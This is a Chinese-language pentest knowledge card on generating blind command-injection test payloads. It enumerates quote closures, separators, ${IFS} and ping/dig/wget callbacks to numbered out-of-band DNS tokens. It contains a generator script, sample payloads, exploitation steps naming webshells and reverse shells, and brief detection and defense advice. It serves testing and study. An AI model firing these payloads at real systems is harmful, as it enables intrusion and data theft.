---
id: web-generic-command-injection-test-payload-matrix-quote-close-separator-oob-token
title: 盲命令注入测试 payload 的组合枚举：前缀 + 引号闭合（" / ' / 空）+ 命令分隔符（; | & 反引号 $() %0a）+ 带外命令（ping/dig/wget）+ 分隔符（空格/Tab/${IFS}）+ 编号 DNS/HTTP 带外标记
type: scenario
domain: web
path: web/generic
technique: command-injection-test-payload-matrix-quote-close-separator-oob-token
tags:
- command-injection
- blind
- payload-generation
- quote-escape
- ifs
- dnslog
- oob
- testing
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1534
  verified_at: '2026-12-22T14:49:44+08:00'
  notes: 已仅凭正文核对（原文无图片）：payload 结构分解（前缀/闭合/cmd_char/COMMAND/cmd_sep/带外标记）、双引号包裹实例与 inurl 闭合示例、笛卡尔积生成脚本（cmd_char × close × cmd × cmd_sep、编号带外标记、跳过 ping+${IFS}）均与正文一致，属手法类原子卡（盲命令注入测试 payload 构造与枚举方法），非纯工具介绍；已把原稿输出示例改为原文节选的前 9 条（原稿第 3 条漏反引号、第 10 条误作 |wget），并把 ping+${IFS} 跳过原因改为原文未说明；原文作者名/平台名未入卡，域名占位符已改写。dedup 排除自身后无 likely_duplicate（related 2：include 参数闭合编码卡、SQL 闭合差分卡，均非同一场景）。未实跑脚本。
url: /docs/web/generic/web-generic-command-injection-test-payload-matrix-quote-close-separator-oob-token/
draft: false
kb_aliases:
- 命令注入测试 payload 生成
- 命令注入 payload 结构 前缀 闭合 分隔符
- 盲命令注入 引号闭合 枚举
- ${IFS} 命令注入 测试
- 命令注入 带外标记 编号 枚举
- 命令注入 payload 矩阵
---

## 一句话结论

盲命令注入（无回显）的测试 payload 可拆成「前缀 + 闭合引号 + 命令分隔符 + 带外命令 + 分隔符 + 带外标记 + 分隔符 + 闭合引号 + 后缀」各段做笛卡尔积枚举：闭合取 `"` / `'` / 空，命令分隔符取 `;`、`|`、`&`、反引号、`$()`、`%0a`，命令取 `ping` / `dig` / `wget`，分隔符取空格 / Tab / `${IFS}`，带外标记用带编号的 DNS/HTTP 回连域名；逐个发出后看哪条带回连，即可确定注入存在及其引号上下文。

## 原理

- **拼接上下文决定 payload 结构**：如 `shell_exec("cd " .$exec_path. "; sh fgrep_union.sh \"" .$inurl."\" \"".$data_base."\" \"".$port."\" ...")` 中每个参数都被双引号包裹，`site=xx.com;attack;` 这种不带闭合的简单 payload 不再适用，必须先闭合前面的 `"`，注入命令后再补 `"` 收尾并保留后缀（原文 payload：`inurl=xxx";command;"xxx`）。
- **基本 payload 的组成**（原文表格）：
  - 前缀 PREFIX（原字符串片段，可空）
  - 闭合 close：`"`、`'`、空字符
  - 命令拼接 cmd_char：`;`、`|`、`&`、反引号、`$()`、换行 `%0a`
  - 执行语句 COMMAND
  - 命令拼接 cmd_char（同上）
  - 闭合 close
  - 后缀（PREFIX）
- **COMMAND 部分**：盲注入一般把结果经第三方信道带回（DNS 或 HTTP 请求），如 `wget xxx.oob-domain`、`ping xxx.oob-domain`；即 命令 = `wget` / `curl` / `ping` / `dig`，分隔符 cmd_sep = 空格 / Tab / `${IFS}`（利用环境变量得到空格），参数 = 自己的带外标记（带编号的子域名）。
- **枚举生成**：脚本对 cmd_char × close × cmd × cmd_sep 做笛卡尔积，把 `{COMMAND}`、`{CMDSEP}`、`{oob_token}` 等占位符替换为具体值并给每个 payload 编号（`1.<标记>`、`2.<标记>`…），发送时把占位符换成自己的 DNSLog/HTTP 接收地址；在带外平台日志里看哪个编号被回连，就说明哪条 payload 的闭合 + 分隔符组合生效。
- **小坑**：`ping` 与 `${IFS}` 的组合被生成器跳过（原文 `if '${IFS}' == a and 'ping' in e: pass`，原文未说明跳过原因）；`wget` / `dig` 等不受此限制。

## 触发条件

- 应用把参数拼进 shell 命令（`shell_exec` / `system` / `exec` 等），输出无回显或不可见；
- 目标可出网（DNS/HTTP）到攻击者的带外接收端（DNSLog 平台等）；
- 已知或可猜测拼接上下文（是否带引号、引号类型），以选对闭合符。

## 利用步骤

1. 判断上下文：看代码/报错/行为确定参数是否被引号包裹（`"`、`'`）或裸拼。
2. 选带外命令与标记：`ping` / `dig` / `wget` + 自己的 DNSLog 域名。
3. 按矩阵生成 payload：PREFIX + close + cmd_char + COMMAND + cmd_sep + 编号.带外标记 + cmd_char + close + SUFFIX。
4. 逐个发送（注意 URL 编码），在 DNSLog/HTTP 日志中看哪个编号被回连 → 该 payload 的闭合与分隔符组合生效。
5. 用生效组合把 COMMAND 换成实际命令（写 webshell / 反弹 / 读文件外带）。

## PoC

原文生成脚本（Python 2，占位符与域名已改写）：

```python
PREFIX = 'a.example.com'
SUFFIX = 'a.example.com'
cmd_sep = ['${IFS}', '\t', ' ']
cmd_char = [['`','`'], ['$(',')'], [';',';'], ['|','|'], ['&','&'], ['%0a','%0a']]
close = ["'", '"', '']
cmd = ['ping', 'dig', 'wget']

payload = []
payload.append('{COMMAND}'+'{CMDSEP}'+'{oob_token}')
for b in cmd_char:
    payload.append(b[0]+'{COMMAND}'+'{CMDSEP}'+'{oob_token}'+b[1])
    for c in close:
        payload.append(PREFIX+c+b[0]+'{COMMAND}'+'{CMDSEP}'+'{oob_token}'+b[1]+c+SUFFIX)

i = 1
for e in cmd:
    for a in cmd_sep:
        if '${IFS}' == a and 'ping' in e:
            pass
        else:
            for _ in payload:
                _ = _.replace('{COMMAND}', e).replace('{CMDSEP}', a).replace('{oob_token}', str(i)+'.{oob_token}')
                i = i + 1
                print _
```

输出示例（发送时把 `{oob_token}` 换成自己的接收地址；原文输出节选前 9 条，域名已改写）：

```text
ping 1.{oob_token}
`ping 2.{oob_token}`
da.example.com'`ping 3.{oob_token}`'da.example.com
da.example.com"`ping 4.{oob_token}`"da.example.com
da.example.com`ping 5.{oob_token}`da.example.com
$(ping 6.{oob_token})
da.example.com'$(ping 7.{oob_token})'da.example.com
da.example.com"$(ping 8.{oob_token})"da.example.com
da.example.com$(ping 9.{oob_token})da.example.com
......
```

## 变体与关联

- 带外通道单卡：[[web-generic-command-injection-blind-exfil-wget]]、[[web-generic-command-injection-blind-exfil-icmp-ping-p]]、[[web-generic-command-injection-blind-exfil-dns-numbered-chunks]]、[[web-generic-command-injection-ping-dnslog-token-loop-exfil]]
- 引号/换行闭合 + URL 编码：[[web-generic-command-injection-include-param-quote-newline-urlencoding]]
- API 是否经 shell 的判定：[[web-generic-command-injection-api-shell-semantics]]
- 过滤绕过（`${IFS}` 等）：[[web-php-rce-ifs-backslash-filter-write-webshell]]、[[web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe]]
- 变体：`%0a` 用换行分隔新命令；`$IFS$9` 可替代 `${IFS}`（见关联卡）。

## 检测与防御

- 检测：请求参数中出现 `;`、`|`、`&`、`$(`、反引号、`%0a`、`${IFS}` 与 `ping` / `dig` / `wget` / `curl` 的组合；出站 DNS/HTTP 到外部域名的异常请求。
- 防御：不把用户输入拼进 shell（参数数组 + 白名单校验）；对元字符过滤/转义；出站限制到白名单。
